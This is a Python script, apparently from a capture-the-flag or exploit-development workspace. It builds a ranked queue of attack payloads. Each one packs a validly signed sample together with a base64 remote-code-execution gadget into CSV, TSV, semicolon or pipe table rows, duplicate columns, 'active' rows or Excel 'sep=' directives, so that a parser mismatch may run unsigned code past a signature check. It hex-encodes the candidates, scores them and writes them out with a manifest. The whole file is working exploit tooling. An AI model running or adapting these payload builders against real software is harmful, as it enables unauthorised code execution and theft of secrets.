#!/usr/bin/env python3
"""Build a compact queue for CSV/TSV/table-style inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-csv-table-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def q(value: bytes) -> bytes:
    return b'"' + value.replace(b'"', b'""') + b'"'


def row(delim: bytes, values: list[bytes]) -> bytes:
    return delim.join(q(value) for value in values) + b"\n"


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if pattern in {"two_rows_valid_then_rce", "duplicate_columns_valid_then_rce", "active_row_next"}:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "sep_directive" in pattern or "duplicate_inner_columns" in pattern:
        value += 25
    value -= int(rec.get("body_len", 0)) // 650
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"delimiter:{rec.get('delimiter')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(delim_name: str, delim: bytes, valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    rows: list[tuple[str, str, bytes]] = []
    for fieldset, payload_key, digest_key in fieldsets:
        header = row(delim, [payload_key, digest_key])
        valid_row = row(delim, [valid_b64, valid_digest])
        rce_row = row(delim, [rce_b64, valid_digest])
        rows.extend(
            [
                ("two_rows_valid_then_rce", fieldset, header + valid_row + rce_row),
                ("two_rows_rce_then_valid", fieldset, header + rce_row + valid_row),
                (
                    "duplicate_columns_valid_then_rce",
                    fieldset,
                    row(delim, [payload_key, digest_key, payload_key, digest_key])
                    + row(delim, [valid_b64, valid_digest, rce_b64, valid_digest]),
                ),
                (
                    "duplicate_columns_rce_then_valid",
                    fieldset,
                    row(delim, [payload_key, digest_key, payload_key, digest_key])
                    + row(delim, [rce_b64, valid_digest, valid_b64, valid_digest]),
                ),
                (
                    "active_row_next",
                    fieldset,
                    row(delim, [b"id", payload_key, digest_key, b"active"]) + row(delim, [b"0", valid_b64, valid_digest, b"0"]) + row(delim, [b"1", rce_b64, valid_digest, b"1"]),
                ),
                (
                    "active_row_current",
                    fieldset,
                    row(delim, [b"id", payload_key, digest_key, b"active"]) + row(delim, [b"1", rce_b64, valid_digest, b"0"]) + row(delim, [b"0", valid_b64, valid_digest, b"1"]),
                ),
            ]
        )
        if delim_name == "semicolon":
            rows.extend(
                [
                    ("excel_sep_directive_valid_then_rce", fieldset, b"sep=;\n" + header + valid_row + rce_row),
                    ("excel_sep_directive_rce_then_valid", fieldset, b"sep=;\n" + header + rce_row + valid_row),
                ]
            )
    rows.extend(
        [
            ("inner_rows_valid_then_rce", "inner", row(delim, [b"inner"]) + row(delim, [valid_b64 + valid_digest]) + row(delim, [rce_b64 + valid_digest])),
            ("inner_rows_rce_then_valid", "inner", row(delim, [b"inner"]) + row(delim, [rce_b64 + valid_digest]) + row(delim, [valid_b64 + valid_digest])),
            (
                "duplicate_inner_columns_valid_then_rce",
                "inner",
                row(delim, [b"inner", b"inner"]) + row(delim, [valid_b64 + valid_digest, rce_b64 + valid_digest]),
            ),
            (
                "duplicate_inner_columns_rce_then_valid",
                "inner",
                row(delim, [b"inner", b"inner"]) + row(delim, [rce_b64 + valid_digest, valid_b64 + valid_digest]),
            ),
        ]
    )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")
    delimiters = [
        ("csv", b","),
        ("tsv", b"\t"),
        ("semicolon", b";"),
        ("pipe", b"|"),
    ]

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for delim_name, delim in delimiters:
            for pattern_name, fieldset, inner in make_records(delim_name, delim, valid_b64, valid_digest, rce_b64):
                body = outer_hex(inner)
                candidates.append(
                    {
                        "label": safe(f"{len(candidates):05d}_{delim_name}_{pattern_name}_{fieldset}_{variant_name}.bak"),
                        "body": body,
                        "loader_target": "rce_inner_csv_table",
                        "rce_variant": variant_name,
                        "delimiter": delim_name,
                        "pattern": pattern_name,
                        "fieldset": fieldset,
                        "inner_len": len(inner),
                        "body_len": len(body),
                        "body_sha256": hashlib.sha256(body).hexdigest(),
                        "note": "valid signed sample and RCE base64 are encoded as CSV/TSV/table rows, duplicate columns, active rows, or spreadsheet sep-directive records",
                    }
                )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_csv_table_rank"] = idx
        rec["inner_csv_table_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "delimiters": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("delimiters", str(rec.get("delimiter"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
